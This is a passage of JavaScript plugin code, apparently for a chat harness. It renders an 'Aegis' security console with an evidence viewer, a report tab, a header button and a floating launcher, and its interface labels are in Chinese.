                                  item.category === "E"
                                    ? "aegis-badge-blue"
                                    : item.category === "F"
                                    ? "aegis-badge-green"
                                    : item.category === "R"
                                    ? "aegis-badge-red"
                                    : "aegis-badge-amber"
                                }`,
                              },
                              `${item.id} · ${item.label}`
                            ),
                            h("span", { style: { fontSize: "11px", color: "#64748b" } }, item.role || "")
                          ),
                          h("div", { style: { fontSize: "12px", color: "#e2e8f0", lineHeight: 1.4 } }, item.summary),
                          item.relPath
                            ? h("div", { style: { fontSize: "11px", color: "#34d399", marginTop: "4px" } }, `📄 点击查看磁盘原件: ${item.relPath}`)
                            : null
                        )
                      )
                ),
                h(
                  "div",
                  { style: { display: "flex", flexDirection: "column" } },
                  h(
                    "div",
                    { style: { fontSize: "13px", fontWeight: 700, marginBottom: "8px", color: "#94a3b8" } },
                    evDetail
                      ? `磁盘证据原件检视器 — ${evDetail.id} (${evDetail.filePath || ""}) ${evDetail.sha256 ? `[SHA256: ${evDetail.sha256.slice(0, 16)}...]` : ""}`
                      : "点击左侧任意 E# 证据条目查看磁盘原始报文与日志"
                  ),
                  h("pre", { className: "aegis-pre", style: { flex: 1 } }, evDetail ? evDetail.content : "尚未选择 E# 证据原件")
                )
              ),

            // TAB 4: REPORT
            tab === "report" &&
              h(
                "div",
                null,
                h(
                  "div",
                  { style: { display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: "10px" } },
                  h("span", { style: { fontSize: "13px", fontWeight: 700, color: "#94a3b8" } }, `终审安全评估报告 (runs/${state.runId || ""}/report.md)`),
                  h("button", { className: "aegis-btn aegis-btn-primary", onClick: handleBuildReport }, "🔄 重新生成报告")
                ),
                h("pre", { className: "aegis-pre" }, reportText || "尚未生成报告，请点击上方「生成/刷新评估报告」或先运行一次实战演练。")
              )
          )
        )
      );
    }

    // Header Action Button injected into DeepSeek Harness conversation header
    function AegisHeaderAction() {
      const [open, setOpen] = useState(false);
      useEffect(() => {
        ensureStyles();
        const onKey = (e) => {
          if (e.key === "Escape" && open) setOpen(false);
        };
        window.addEventListener("keydown", onKey);
        return () => window.removeEventListener("keydown", onKey);
      }, [open]);

      return h(
        React.Fragment,
        null,
        h(
          "button",
          {
            type: "button",
            className: "aegis-hdr-btn",
            onClick: () => setOpen(true),
            title: "打开 Aegis 安全协同控制台 (Steps / 任务板 / 证据黑板 / 白名单访问控制)",
          },
          "🛡️ Aegis 安全控制台"
        ),
        open && typeof document !== "undefined" ? ReactDOM.createPortal(h(AegisConsoleModal, { open, onClose: () => setOpen(false) }), document.body) : null
      );
    }

    // Floating quick launcher so user can also open Aegis Console from the welcome screen
    function mountFloatingLauncher() {
      if (typeof document === "undefined") return;
      ensureStyles();
      const containerId = "aegis-floating-launcher-root";
      if (document.getElementById(containerId)) return;
      const div = document.createElement("div");
      div.id = containerId;
      document.body.appendChild(div);

      function FloatingApp() {
        const [open, setOpen] = useState(false);
        return h(
          React.Fragment,
          null,
          h(
            "button",
            {
              type: "button",
              className: "aegis-fab",
              onClick: () => setOpen(true),
            },
            "🛡️ Aegis 安全控制台"
          ),
          open ? h(AegisConsoleModal, { open, onClose: () => setOpen(false) }) : null
        );
      }

      if (ReactDOM.createRoot) {
        ReactDOM.createRoot(div).render(h(FloatingApp));
      } else if (ReactDOM.render) {
        ReactDOM.render(h(FloatingApp), div);
      }
    }

    const inject = ["slots"];

    function apply(ctx) {
      ensureStyles();
      mountFloatingLauncher();

      ctx.slots.inject("conversation.session.header.actions", () =>
        ctx.slots.register(
          {
            name: "conversation.session.header.actions",
            id: "aegis-console",
            order: -30,
          },
          AegisHeaderAction
        )
      );
    }

    exports.apply = apply;
    exports.inject = inject;
    return module.exports;
  },
});
